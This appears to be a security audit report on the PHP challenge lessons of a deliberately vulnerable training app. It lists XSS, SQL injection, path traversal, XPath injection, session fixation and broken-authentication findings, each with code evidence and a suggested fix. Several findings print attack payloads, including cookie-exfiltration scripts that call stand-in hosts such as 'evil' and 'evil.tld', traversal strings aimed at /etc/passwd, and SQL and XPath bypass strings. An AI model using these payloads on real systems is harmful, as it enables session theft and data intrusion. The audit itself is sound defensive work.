
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped POST parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are written verbatim into the HTML response with no output encoding or escaping (`htmlspecialchars`). An attacker can submit a form with `user=<script>...</script>` or `resource="><img src=x onerror=alert(document.cookie)>` and the payload is reflected into the page served to the victim, executing arbitrary JavaScript in the context of the application's origin. This allows session/cookie theft, CSRF-token exfiltration, and acting as the victim (including completing the lesson or altering account state). The same unescaped values are also used for the `Access Granted`/`Access Denied` branch output at lines 78 and 84, so both success and failure paths are injectable. The user lookup itself is parameterized (line 152), so the injection point is exclusively the reflected output.

### [MEDIUM] Broken access control: low-privilege role granted privileged permission
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-863
- **Evidence**:
```php
\jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: `$permId5` is the `account_manager` permission, which is normally reserved for the `admin` role (`$roleId4`, line 138). Line 139 additionally assigns it to the plain `user` role (`$roleId2`), which is bound to user 101 ("Shivam"). As a result, a low-privileged user passes the `\jf::Check($resource, $userId)` gate at line 76 for the `account_manager` resource and is granted access, and the completion condition at line 79 (`$userId != getUserId("Mark")`) is satisfied by a non-admin account. This is a privilege-escalation / incorrect permission assignment flaw: the access-control matrix is not enforced as designed, so any user in the `user` role can reach administrator-only functionality.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization check on the "Delete" action (business-layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:104`
- **CWE**: CWE-862 (Missing Authorization) / CWE-863 (Incorrect Authorization)
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The only server-side checks performed before the destructive operation are "is the target the logged-in user?" and a *cosmetic* role check that merely flags lesson completion. There is no check that the logged-in user actually holds the `admin` role before `deleteUser()` is invoked. The UI (`showScreen2()`) only renders the "Delete" button for admins, but that is a client-side restriction. An authenticated low-privileged user (e.g. `larry`/`larry`, an employee) can simply POST `action=Delete&user=<admin id>` and the row for the admin (`John Wayne`) is deleted from `lesson_BusinessLayerAccessControl_users`, i.e. arbitrary account deletion / persistent denial of service. The same pattern applies to the `View` action below.

### [MEDIUM] Insecure direct object reference – any user can view another user's PII and credit card data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:205`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862
- **Evidence**:
```php
private function showScreen3()
{

    $userDetails = $this->getUsers($_POST['user']);

    $this->htmlContent .= "<div class='row'>
            <div class='col-md-6 col-md-offset-1'>
                <table class='table table-striped'>
                    ...
                    <td>$userDetails[cc_no]</td>
                    ...
                    <td>$userDetails[cc_limit]</td>
```
- **Explanation**: The `View` handler fetches the record for the attacker-supplied `$_POST['user']` identifier with no ownership or role verification. An employee (or any logged-in user) can request `action=View&user=7` and receive the admin's street address, phone, salary and full credit-card number and limit, which are rendered into the page. This is a horizontal/vertical privilege escalation exposing sensitive personal and financial data (CWE-862/CWE-639).

### [MEDIUM] Plaintext storage of user passwords
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:301`
- **CWE**: CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```php
"CREATE TABLE ".self::TABLE_NAME."(id int not null auto_increment primary key,
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
...
('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
...
('admin', 'John', 'Wayne', 'john', '129 Third St',
```
- **Explanation**: Passwords are stored and compared in clear text (see `validateLogin()` at line 265, which does `WHERE id = ? and password = ?`). Anyone with read access to the database (SQL injection elsewhere, backup file, DB account compromise) immediately obtains every user's password, including the admin account, and the same credentials can be reused against other systems. Passwords should be stored as salted hashes (e.g. bcrypt/Argon2) and verified with `password_verify()`.

### [LOW] Database values echoed into HTML without output encoding (stored XSS sink)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:212`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
<tr>
    <th>First Name</th>
    <td>$userDetails[first_name]</td>
</tr>
...
<td>$userDetails[cc_no]</td>
```
- **Explanation**: Record fields are interpolated directly into the HTML response with no `htmlspecialchars()`/`htmlentities()` escaping (same pattern at lines 129, 161, 169, 181). Any value in the user table containing markup (`<script>`, `" onmouseover=...`) is executed in the victim's browser when the record is rendered, allowing session/cookie theft and CSRF-token exfiltration. The current seed data is benign, but any write path into this table (or a DB-level compromise) turns this into stored XSS. All output should be escaped with `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')`.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass — error path grants a successful login
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-636 (Not Failing Securely) / CWE-287 (Improper Authentication)
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session holding the attacker-supplied username is written **before** the credential check, and the "authentication failed" branch is the only place that removes it. Any error raised while evaluating the condition (e.g. omitting the `password` parameter so that `$_POST['password']` triggers an undefined-index error that the framework's error handler converts into an `ErrorException`, or passing an array value such as `password[]=x` which makes the comparison throw a `TypeError`/notice) is swallowed by the `catch (\Exception $e)` block. In that case the session is never deleted, `setCompleted(true)` marks the lesson solved, and the subsequent `getSessionData(self::SESSION_NAME)` at line 99 returns the attacker's username, producing the "logged in" welcome page. The lesson therefore authenticates a user who supplied no valid credentials: an attacker only needs to submit `username=<anything>&submit=Submit` (or a malformed `password[]`) to bypass authentication entirely. The fix is to fail closed: validate the presence and type of all parameters up front, and delete the session / deny access in the `catch` block as well.

### [MEDIUM] Reflected XSS through the username value echoed into the welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:118-123`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
private function showWelcomeMessage($username)
{
    $this->removeHTMLForm();
    $this->htmlContent .= "<h4>Welcome $username.</h4><br>
    <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
}
```
- **Explanation**: The value stored in the session is the raw `$_POST['username']` (line 76) and it is interpolated into the HTML response with no output encoding or escaping. Combined with the fail-open path above (submitting `username=<script>...</script>` while omitting/malforming `password` keeps the session alive), the attacker-controlled string is rendered back into the page and executes in the victim's browser. This allows session/cookie theft, CSRF token exfiltration, or arbitrary actions performed as the victim. The value should be HTML-escaped (e.g. `htmlspecialchars($username, ENT_QUOTES, 'UTF-8')`) before being written into the page.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Forced Browsing – administrative configuration page served without any authorization check
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425 (Direct Request / Forced Browsing), CWE-862 (Missing Authorization)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The privileged "configuration" view (which, per the lesson text, allows resetting the administrator password) is rendered purely on the basis of the attacker-supplied request path `__r` ending in `/conf`. There is no check of the caller's role, session privilege level, or any server-side authorization token before `showConfig()` is invoked, and the page is a plain guessable URL (`.../conf`). Any authenticated (or even unauthenticated, depending on the front controller) user can therefore request the admin configuration endpoint directly — bypassing the intended navigation flow — and reach functionality that should be restricted to administrators. The lesson content itself states "You can reset the admin password", so the impact is unauthorized access to administrative functionality (privilege escalation / unauthorized password reset), which is exactly the forced-browsing weakness this challenge demonstrates. The fix is to enforce a server-side authorization check (e.g. verify an admin role/session flag) before rendering the configuration page rather than relying on the URL alone.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded credentials / password stored in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The administrator account name and its plaintext password are embedded as class constants in the application source (and are also published in the lesson hints/flow, since the correct username and favourite colour are the only "secrets" needed to trigger the disclosure at line 73). Anyone with read access to the repository, a backup, or the deployed source tree obtains the credential directly, and the credential is reused for the privileged `admin` account. Credentials must never be stored in code; they belong in a properly hashed store (e.g. `password_hash()` with bcrypt/argon2) outside the source tree.

### [MEDIUM] No brute-force protection / rate limiting on credential-guessing endpoint
- **File**: `challenges/single/ForgotPassword/index.php:71-87`
- **CWE**: CWE-307
- **Evidence**:
```php
          if (isset($_POST['submit'])) {

              if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
                  // If the submission is correct
                  $this->setCompleted(true);
                  ...
                  $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                  $this->htmlContent .= $message;
              } else {
                  //Invalid combination
                  $this->addErrorMessage("Invalid Request.");
              }
          }
```
- **Explanation**: The password-recovery "authentication" step relies solely on a username plus a low-entropy secret (a favourite colour from a handful of values) and applies no lockout, throttling, CAPTCHA, delay, or attempt counter — the code itself even advertises this ("There is no lock out policy in place, brute force your way!"). An attacker can script requests over the small username/colour space and, on the matching combination, the server hands back the plaintext password in the response body. Recovery flows must be rate-limited and must never return the existing password; a reset token e-mailed to the account owner should be used instead.

### [LOW] User-supplied POST value echoed into HTML without output encoding
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
                  $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                  $this->htmlContent .= $message;
```
- **Explanation**: `$_POST['username']` is concatenated straight into the HTML that is rendered back to the browser with no `htmlspecialchars()`/`htmlentities()` encoding, so any markup in the parameter is interpreted as HTML by the client. In this specific handler the branch is only reached when the submitted value equals the literal `admin`, which currently limits practical exploitation, but the pattern is unsafe and becomes immediately exploitable the moment the equality check is relaxed (e.g. case-insensitive comparison, or the value being sourced from a database/cookie). All dynamic output must be passed through `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')` before being appended to the page.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Sensitive session cookie set without HttpOnly and Secure flags
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` carries a session-like identifier (`SESSION-123456678`) and is created with the `httponly` parameter explicitly set to `false`, and with no `secure` flag, no `path` and no `domain` restriction. Any script running in the page's origin (for example via a reflected/stored XSS elsewhere in the application, or via a browser extension/Man-in-the-Middle on plain HTTP) can read `document.cookie` and exfiltrate the session token, and the cookie is also transmitted over unencrypted HTTP where it can be sniffed on the network. The `secure` flag should be enabled and the cookie should be marked `HttpOnly` for session material.

### [MEDIUM] Lesson completion can be triggered by an arbitrary request parameter
- **File**: `challenges/single/HTTPOnly/index.php:81`
- **CWE**: CWE-285
- **Evidence**:
```
if (isset($_POST['success'])) {
     $this->setCompleted(true);
}
```
- **Explanation**: The completion check performs no validation of the submitted answer or of any server-side state. Any client that simply POSTs `success=1` (e.g. `curl -d 'success=1'`) is unconditionally marked as having completed the lesson, bypassing the intended challenge logic and the `httpOnly` verification branch above. This is a business-logic/access-control flaw: the "solution" state is client-controlled rather than being derived from a server-side check of the submitted answer.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side controlled price field used for server-side price calculation (Parameter Tampering / Missing Server-Side Validation)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-472 (External Control of Assumed-Immutable Web Parameter)
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    $amountCharged = $_POST['quantity'] * $_POST['price'];
    $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

    if ($_POST['price'] < 3000) {
        $this->setCompleted(true);
    }
}
```
- **Explanation**: The unit price is taken verbatim from the attacker-controlled `$_POST['price']` parameter (a hidden form field) and is used both to compute the amount charged and to decide whether the lesson/order is valid. There is no server-side lookup of the real price for the product; the value is fully trusted from the request. An attacker simply intercepts the request (Burp/curl) and rewrites the hidden field, e.g. `price=1&quantity=1&submit=1`, causing the server to charge $1 instead of the real price and to satisfy the `price < 3000` business check, completing the order for free. The same applies to `quantity`. Any real deployment of this pattern is a direct price-manipulation / business-logic bypass vulnerability (CWE-602/CWE-472); the fix is to derive the price server-side from the product identifier and never accept it from the client.

## challenges/single/LogSpoofing/index.php

### [MEDIUM] Reflected XSS via unescaped `username` parameter
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `username` POST value is concatenated directly into the HTML response with no output encoding (`htmlspecialchars()`/`htmlentities()`). Submitting `username=<script>alert(document.cookie)</script>` reflects the payload verbatim into the page and executes it in the victim's browser in the context of the WebGoat origin, allowing session/cookie theft or arbitrary actions performed as the victim. The `str_replace("\n", "<br>", ...)` on line 71 further injects raw HTML markup (`<br>`) into the output, confirming that the value is treated as markup rather than data. Additionally, the extra `urldecode()` on line 67 double-decodes the input (PHP already URL-decodes `$_POST`), so payloads can also be smuggled in double-encoded (`%253cscript%253e`), bypassing naive upstream filters.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via concatenated station parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The user-supplied `$_POST['station']` value is passed straight into `getWeatherInfo()` and concatenated into a raw SQL string with no type check, casting, or parameterization. An attacker can submit `101 OR 1=1` to dump all rows, or use boolean/time-based blind techniques (e.g. `101 AND SLEEP(5)`) or UNION-based injection to extract arbitrary data from the database (credentials, other users' data). Since the query is executed with the application's DB privileges, this gives full read access to the backing database and potentially further compromise depending on the DB user.

### [MEDIUM] Reflected XSS through unescaped POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is echoed directly into the HTML response without `htmlspecialchars()` or any encoding. An attacker can craft a form/link that posts a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>` as the `station` value; the payload is rendered back in the page and executes in the victim's browser session, allowing session hijacking or phishing. The same unescaped output pattern is repeated for the query result rows at lines 111-116, which additionally permits stored XSS if injected content is persisted through the SQL injection above.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal in file read parameter allows arbitrary file disclosure
- **File**: `challenges/single/PathBasedAccessControl/index.php:86`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly onto `$allowedDir` with no validation, canonicalization (`realpath()`), or whitelist check against the directory listing produced by `scandir()`. An attacker submits `file=../../../../../../etc/passwd` (or `....//....//etc/passwd` to defeat naive filters) and the server reads and returns the contents of any file readable by the web server user — e.g. `/etc/passwd`, application source code, configuration files, or credential stores such as `wp-config.php`/`.env`. The check `strpos($fileName, "/") != false` even confirms the intended exploit path is a directory separator. Impact: arbitrary local file disclosure.

### [MEDIUM] Reflected XSS via unescaped file name and file contents
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
$this->htmlContent .= file_get_contents($filePath);
$this->htmlContent .= "</pre>";
```
- **Explanation**: Both `$fileName` (attacker-controlled POST value) and the contents of the read file are concatenated into the HTML response with no `htmlspecialchars()`/output encoding. Submitting `file=<script>alert(document.cookie)</script>` (or any payload that resolves to an existing file, or a crafted filename containing HTML) causes the payload to be rendered in the victim's browser. Combined with the traversal above, an attacker can also plant a file containing JavaScript and have it executed in the context of the application origin, enabling session theft or CSRF-token exfiltration. Fix: escape all dynamic output with `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')`.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via lesson "email content" echoed without escaping
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
    private function showStage2($emailContent)
    {
        $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
        $this->htmlContent .= $emailContent;
    }
```
- **Explanation**: `$emailContent` is the raw, attacker-controlled `$_POST['content']` value stored in the session at line 79 (`$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']);`). It is concatenated directly into the HTML response with no `htmlspecialchars()`/encoding. An attacker (or any user) who submits a Stage 1 payload such as `<script>document.location='//evil/?c='+document.cookie</script>` will have that script executed in the browser of every user who later reaches Stage 2 of the lesson (the content is persisted in the session and re-rendered on each request). This yields session-cookie theft and arbitrary actions in the victim's authenticated context.

### [MEDIUM] Reflected XSS through unsanitized `HTTP_HOST` / `REQUEST_URI` in HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
    private function replaceURLInContent()
    {
        $anchor = "<a href='?'";
        $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";

        $this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
    }
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is fully attacker-controlled (it is the client-supplied `Host` header) and `$_SERVER['REQUEST_URI']` is the raw request path/query. Both are injected verbatim into a single-quoted HTML attribute. A request with `Host: evil.com' onmouseover='alert(document.cookie)` (or a crafted `REQUEST_URI` containing `'` and event handlers) breaks out of the `href` attribute and injects arbitrary markup/JavaScript into the Stage 1 page, which is rendered for every visitor. No output encoding is applied.

### [MEDIUM] Session fixation: session identifier is never regenerated on successful login
- **File**: `challenges/single/SessionFixation/index.php:87`
- **CWE**: CWE-384
- **Evidence**:
```php
        } elseif ($this->getSessionData(self::SESSION_LEVEL) == 3 && isset($_POST['stage3'])) {
            // Submission of Stage 3
            if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                // Valid Login
                $this->saveSessionData(self::SESSION_LEVEL, 4);
            } else {
                $this->addErrorMessage("Invalid Login credentials");
            }
```
- **Explanation**: After successful authentication the code only writes a level marker into the existing session; it never calls `session_regenerate_id(true)` (nor any equivalent) to issue a fresh session identifier. The attacker-chosen session/SID value supplied via `$_GET['SID']` (accepted at lines 83–86 and 95–97 and stored as the session identifier for the lesson) therefore remains valid across the privilege transition to the authenticated state. An attacker who plants a known session ID in a victim's browser (e.g. via a link containing the SID) retains access to the authenticated session, which is the classic session-fixation account takeover.

### [LOW] Hardcoded authentication credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "Jane";
    const PASSWORD = "tarzan";
```
- **Explanation**: The account password is embedded directly in the source file and compared with a plain `==` string comparison (line 89), with no hashing, salting, or externalized secret storage. Anyone with read access to the repository/deployment artifacts obtains valid credentials, and the plaintext comparison also makes the credential trivially recoverable from the source rather than from a protected credential store.

### [LOW] Missing CSRF protection on state-changing POST requests
- **File**: `challenges/single/SessionFixation/index.php:74`
- **CWE**: CWE-352
- **Evidence**:
```php
        if (isset($_POST['stage1'])) {  // Stage 1 submission
            $validLink = "?SID=";
            if (strpos($_POST['content'], $validLink)) {
                // If SID is present in the URL
                $this->saveSessionData(self::SESSION_LEVEL, 2);  // Stage 2
                $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: The Stage 1 and Stage 3 POST handlers change server-side session state (progress level, stored email content, authentication state) without validating an anti-CSRF token or checking the `Origin`/`Referer` headers. A malicious third-party page can auto-submit a form to the lesson endpoint, driving a victim's session through the stages and injecting attacker-chosen content (which is later rendered unescaped, see the XSS finding above).

## challenges/single/WeakAuthenticationCookie/index.php

### [CRITICAL] Forgeable authentication cookie: reversible, unsalted-by-design encoding with no integrity check
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-345
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME1);
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME2);
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
    // If the cookie is correctly guessed
    $this->showWelcomeMessage(self::USERNAME3);
    $this->setCompleted(true);
}
```
- **Explanation**: The `AuthCookie` value is produced by `encode()` (lines 131-138), which merely shifts every character by +1 and then reverses the string — a fully reversible, keyless transformation. The only "secret" is the hardcoded constant `SALT = "12345"` (line 35) and the well-known usernames `webgoat`/`owasp`/`alice`. Any attacker can compute the valid cookie for any account offline, e.g. `encode("alice12345")` → `!bjdif!54321` reversed/shifted, and simply set `AuthCookie` in the browser to impersonate `alice` (an account that is never reachable through the login form) or `webgoat`/`owasp`. The server performs no HMAC/signature verification and no server-side session lookup, so the cookie is the sole authentication factor and is trivially forgeable — full authentication bypass.

### [MEDIUM] Authentication cookie set without HttpOnly / Secure flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
setcookie(self::AUTH_COOKIE, "", time() - 3600);
```
- **Explanation**: `setcookie()` is called without the `httponly`, `secure`, or `samesite` options. The session/authentication token is therefore readable by JavaScript (exposed to XSS-driven cookie theft) and is transmitted over plaintext HTTP (sniffable on the wire by a network attacker). The logout path also fails to explicitly delete the cookie with matching attributes, so a stale cookie may persist in the browser depending on defaults.

### [MEDIUM] Hardcoded credentials and hardcoded cryptographic salt in source
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Passwords are compared against the usernames themselves (`$_POST['password'] == self::USERNAME1`), and the "salt" used in the cookie derivation is a five-character constant embedded in the source. Both are immediately available to any reader of the code (or of the public repository), so the credential check provides no real authentication and the cookie derivation provides no secrecy. This is exactly the weakness the lesson demonstrates, but as shipped it is a genuine broken-authentication condition.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection leading to authentication bypass
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643 (Improper Neutralization of Data within XPath Expressions)
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The user-supplied `$_POST['username']` and `$_POST['pass']` values are interpolated directly into the XPath expression with no escaping or parameterization (no `xpath()` with a bound variable / no use of `SimpleXMLElement::xpath()` with quoted literal handling). An attacker can break out of the string literal and inject arbitrary XPath predicates, e.g. submitting `username` = `' or '1'='1` and `pass` = `' or '1'='1`, or `username` = `admin' or '1'='1' or loginID='` to alter the query semantics. This allows bypassing the login check entirely and retrieving every `<employee>` record (loginID, accountno, salary) from `employees.xml`, exposing sensitive data that should only be visible after a successful authentication. Because the injected expression is fully attacker-controlled, it can also be used to extract arbitrary node values from the XML document (blind XPath injection) or trigger errors that leak document structure. The fix is to escape the values (e.g. `str_replace("'", "'&apos;", ...)`) or use a parameterized query with a variable binding so user input is never parsed as XPath syntax.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `pin` parameter
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` POST parameter is inserted verbatim into the HTML response with no output encoding (no `htmlspecialchars()`), and the invalid-input branch is exactly the branch that reflects it. Any non-numeric payload (e.g. `<script>alert(document.cookie)</script>` or `<img src=x onerror=fetch('//evil/?c='+document.cookie)>`) fails `is_numeric()` and is echoed back into the page, executing attacker-controlled JavaScript in the victim's browser in the context of the WebGoat origin. This allows theft of the session cookie (as the lesson hints), reading/submitting the credit-card form fields, or performing actions as the victim. The `strlen($pin) != 3` condition is irrelevant since the reflection occurs in the failure branch, so no length constraint applies to the payload.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unencoded message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
                $this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: The message submitted through `$_POST['message']` (line 65) is stored verbatim in the database by `addMessage()` (parameterized query, so no SQL injection) and later rendered into the page without any output encoding, HTML escaping, or sanitization. An attacker who can post a message (any authenticated user able to submit the form) can inject a payload such as `<script>fetch('//evil.tld/?c='+document.cookie)</script>` or an event-handler payload (`<img src=x onerror=alert(document.domain)>`). When any other user — including an administrator reviewing the lesson or another learner sharing the session — loads the page, the payload executes in their browser in the context of the application's origin. This enables session/cookie theft, CSRF-token exfiltration, account takeover of privileged users, and arbitrary actions performed on behalf of the victim. The fix is to HTML-encode the value on output, e.g. `htmlspecialchars($message['message'], ENT_QUOTES, 'UTF-8')`, or to store and render it as escaped text.

## challenges/single/XSS3/index.php

### [MEDIUM] User-controlled input reflected into page output without output encoding (Reflected / DOM-based XSS)
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
...
        $this->htmlContent .= file_get_contents(__DIR__."/content.html");
```
- **Explanation**: The raw `$_POST['message']` value is taken from the request and handed to `addMessage()` with no `htmlspecialchars()`/`htmlentities()` encoding and no sanitisation, so it is later emitted into the lesson page markup. An attacker can submit a payload such as `message=<script>alert(document.cookie)</script>` (or an event-handler payload such as `<img src=x onerror=alert(1)>`) and have it executed in the victim's browser in the context of the WebGoat origin, allowing session/cookie theft and arbitrary actions performed as the victim. In addition, line 69 injects the static `content.html` fragment into the page; that fragment is the DOM-based sink of this lesson (it reads `document.location.hash` and writes it into the DOM), so a URL such as `.../XSS3#<img src=x onerror=alert(1)>` executes script purely client-side without any server round-trip, bypassing typical server-side filtering. Both paths are unencoded injection of attacker-controlled data into an HTML/JavaScript execution context.
